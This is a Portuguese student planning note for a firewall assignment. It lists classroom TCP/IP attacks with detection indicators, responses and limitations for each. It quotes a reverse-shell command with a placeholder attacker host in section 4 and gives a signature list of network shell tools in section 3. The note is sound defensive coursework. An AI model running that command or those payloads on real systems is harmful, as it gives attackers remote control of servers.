# TP4: ataques que a firewall tem de defender

Fontes: enunciados TP1 (Sniffing and Spoofing), TP2 (TCP Attacks), TP3 (VPN Tunnel), TP4 e notas_prof.txt.
Regra do TP4 (secção 3): detecção + resposta para **todos** os ataques/cenários usados nas aulas; extras não substituem obrigatórios. Usar os nomes das aulas na matriz de rastreabilidade.

Topologia assumida: atacante -> firewall (router, Python + Scapy + NFQUEUE) -> servidor HTTP; logs -> Grafana.

## Ponto prévio de topologia (importante)

Nas aulas, todos os ataques assumem **atacante e vítimas na mesma LAN** (o atacante vê os números de sequência por sniffing). Se o atacante estiver sozinho do lado de fora da firewall, RST e Hijacking não são reproduzíveis, porque o atacante não tem sessão para observar.

Proposta: rede externa com **atacante + cliente legítimo** (mesmo bridge), rede interna com o servidor. O cliente legítimo pode ser um 5.º container ou o próprio atacante a correr tráfego benigno, mas um container separado é mais limpo (o TP4 pede tráfego benigno antes/durante/depois de cada teste).

Serviço: os ataques TCP das aulas são sobre **telnet (23)**. Recomendo o servidor protegido correr HTTP **e** telnet, para reproduzir fielmente o TP2. Alternativa: fazer RST/Hijacking contra uma sessão HTTP keep-alive (funciona, mas afasta-se da terminologia das aulas).

## Ataques obrigatórios

| # | Ataque (nome das aulas) | Origem |
|---|---|---|
| 1 | SYN Flooding Attack | TP2 Task 1 |
| 2 | TCP RST Attack (telnet) | TP2 Task 2 |
| 3 | TCP Session Hijacking | TP2 Task 3 |
| 4 | Reverse Shell via TCP Session Hijacking | TP2 Task 4 |
| 5 | Packet Spoofing (ICMP Echo Request spoofado) | TP1 Task 1.2, 2.2A/B |
| 6 | Sniff-and-then-Spoof (Echo Reply forjado) | TP1 Task 1.4, 2.3 |
| 7 | Packet Sniffing (incl. Sniffing Passwords em telnet) | TP1 Task 1.1, 2.1, 2.1C |
| 8 | Traceroute (reconhecimento) | TP1 Task 1.3 |

O TP3 (VPN Tunnel) não tem ataque; ver secção "TP3" abaixo.

---

### 1. SYN Flooding Attack
- **O que faz:** SYNs com IP/porta/seq de origem aleatórios (spoofados), sem completar o handshake; enche a fila de half-open (SYN_RECV) e impede ligações legítimas. Versões Python (lenta, várias instâncias) e C (rápida).
- **Indicadores na firewall:** taxa de SYN para a porta do serviço; nº de handshakes incompletos por destino (SYN visto, sem ACK final, dentro de janela de tempo); rácio SYN/ACK-final; muitas origens distintas nunca vistas; IPs de origem que não pertencem à subnet da interface de entrada (spoofing).
- **Resposta:** (a) anti-spoofing de ingress: descartar origens fora da subnet externa; (b) rate limit global de SYN à porta do serviço quando passa o limiar; (c) prioridade a clientes "provados" (já completaram handshake antes), análogo ao mecanismo do kernel da Note A; (d) se a origem for única/real: temp block. Extra: SYN proxy/SYN cookies na firewall.
- **Limitações:** origens aleatórias tornam o bloqueio por IP inútil. Python + NFQUEUE pode não aguentar o débito do synflood.c: decidir o comportamento com fila cheia (`--queue-bypass` = fail-open, sem ele = fail-closed) e documentar (o TP4 pede "Failure behavior"). Desligar SYN cookies e fazer `ip tcp metrics flush` no servidor para a medição sem defesa, como no TP2.

### 2. TCP RST Attack
- **O que faz:** RST forjado (IP/porta do cliente ou do servidor, seq correcto obtido por sniffing) que derruba uma sessão telnet estabelecida.
- **Indicadores:** firewall mantém estado por fluxo (seq/ack esperados, MAC, TTL, IP-ID de cada lado). RST com seq diferente do esperado exacto (estilo RFC 5961); RST cujo MAC de origem ou TTL não bate com o histórico do fluxo; RST seguido de dados do lado "resetado" (o par verdadeiro continua a falar).
- **Resposta:** drop do RST suspeito (opcional: challenge ACK); temp block do MAC/IP que o enviou; alerta.
- **Limitações:** com o atacante na mesma LAN do cliente, o IP é igual ao do cliente; distinguir depende do MAC (NFQUEUE dá-o via `get_hw()`) e TTL, que o atacante também pode forjar. RST entre dois hosts do mesmo lado da firewall é invisível.

### 3. TCP Session Hijacking
- **O que faz:** injecta dados numa sessão telnet com seq/ack correctos, levando o servidor a executar um comando.
- **Indicadores:** mesmos fingerprints por fluxo (MAC/TTL/IP-ID inconsistentes); dados com seq que se sobrepõem ou depois colidem com os do cliente verdadeiro (dessincronização, "ACK storm" de ACKs duplicados); assinaturas de payload em telnet (`rm `, `/dev/tcp/`, `nc `, `bash -i`).
- **Resposta:** drop do segmento injectado; opcionalmente terminar o fluxo (RST a ambos) quando há dessincronização; temp block da origem; alerta.
- **Limitações:** assinaturas de payload só funcionam em texto claro; com tráfego cifrado só restam os indicadores de cabeçalho/comportamento.

### 4. Reverse Shell (via Session Hijacking)
- **O que faz:** o comando injectado (`/bin/bash -i > /dev/tcp/<atacante>/9090 0<&1 2>&1`) faz o servidor abrir uma ligação **de saída** para o netcat do atacante.
- **Indicadores:** SYN iniciado pelo servidor protegido para destino/porta não autorizados (o servidor só deve responder a fluxos estabelecidos); assinatura do payload injectado.
- **Resposta:** política de egress default-deny para o servidor: drop/reject + alerta de alta severidade + temp block do destino. É a defesa mais fácil de "Stopped" com evidência clara.
- **Limitações:** reverse shell para uma porta permitida (ex. 80) exige inspecção de conteúdo/comportamento.

### 5. Packet Spoofing (ICMP Echo Request)
- **O que faz:** echo requests com IP de origem falso; a resposta vai para o IP spoofado (base de ataques de reflexão).
- **Indicadores:** IP de origem fora da subnet da interface de entrada (uRPF/ingress filtering); IP da rede interna a chegar pela interface externa; binding IP-MAC diferente do aprendido; taxa de ICMP.
- **Resposta:** drop dos spoofados; rate limit de ICMP echo; alerta.
- **Limitações:** spoofing de um IP **da mesma subnet** do atacante passa no uRPF; só o binding IP-MAC ajuda, e o MAC também é forjável.

### 6. Sniff-and-then-Spoof
- **O que faz:** o atacante vê echo requests na LAN e responde com echo replies forjados; o host acha que X está vivo (1.2.3.4, 10.9.0.99, 8.8.8.8 nas aulas).
- **Indicadores:** firewall guarda os echo requests que a atravessam (id, seq, destino); echo reply sem request pendente, ou duplicado (resposta forjada + real, caso 8.8.8.8); reply de X com MAC/TTL diferente do esperado.
- **Resposta:** drop de replies não solicitados ou duplicados; alerta.
- **Limitações:** só protege pings que atravessam a firewall (ex. servidor a pingar para fora). Se vítima e atacante estiverem na mesma LAN sem a firewall no caminho, é invisível. O caso 10.9.0.99 depende de ARP, que a firewall L3 não vê (ARP spoofing seria um extra).

### 7. Packet Sniffing / Sniffing Passwords
- **O que faz:** captura passiva (promíscuo) de tráfego; no TP1 2.1C, roubo da password telnet.
- **Indicadores:** **a firewall inline não consegue ver sniffing passivo.** O que pode fazer: detectar credenciais em claro a atravessar (`login:`, `Password:` em telnet, `Authorization: Basic` em HTTP) e alertar; extra: detecção de interface em modo promíscuo (ARP probe com MAC de destino falso).
- **Resposta:** política: bloquear ou limitar protocolos em claro (telnet) a origens autorizadas; alerta "credencial em claro exposta".
- **Limitações:** documentar no threat model como fora de alcance da detecção directa; resultado honesto é provavelmente "Detected only" (exposição) ou "Not detected" (sniffing em si). O TP4 aceita isto se explicado.

### 8. Traceroute (reconhecimento)
- **O que faz:** pacotes com TTL crescente para mapear routers (a firewall é um hop e responde ICMP Time Exceeded).
- **Indicadores:** pacotes com TTL a expirar na firewall; sequência de TTLs crescentes da mesma origem; UDP para portas altas 33434+ ou ICMP com TTL baixo.
- **Resposta:** não emitir Time Exceeded para a rede externa (esconder o hop) ou rate limit; alerta de baixa severidade.
- **Limitações:** é reconhecimento, não ataque directo; incluir porque foi tarefa das aulas e é barato.

---

## TP3 (VPN Tunnel)
O TP3 não ensina nenhum ataque, por isso não gera obrigatoriamente uma linha na matriz. Dois usos relevantes:
- **Extra recomendado: túnel não autorizado (evasão).** Um túnel IP-sobre-UDP como o do TP3 (porta 9090) fura a política da firewall. Indicador: payload UDP que faz parse como pacote IPv4 válido; resposta: drop excepto entre endpoints autorizados.
- **Threat model:** o TP4 pede para dizer o que a firewall não inspecciona; tráfego cifrado/túneis cifrados entram aí.

## Extras opcionais (não substituem os obrigatórios)
- ICMP flood / UDP flood (rate limit por origem).
- Port scan (SYN scan): muitas portas distintas por origem em janela curta -> temp block.
- HTTP flood ou Slowloris contra o servidor HTTP (camada aplicação).
- ARP spoofing (MITM, relevante para sniffing na LAN externa).
- Fragmentação IP para evasão de assinaturas.
- Se escolherem BD em vez de HTTP: SQL injection.

## Confirmar com o professor
- Se o TP3 conta como "cenário usado em aula" (túnel) ou fica só como extra.
- Se o Traceroute conta como ataque obrigatório.
- Se reproduzir RST/Hijacking sobre telnet no servidor protegido é aceite (recomendo que sim).
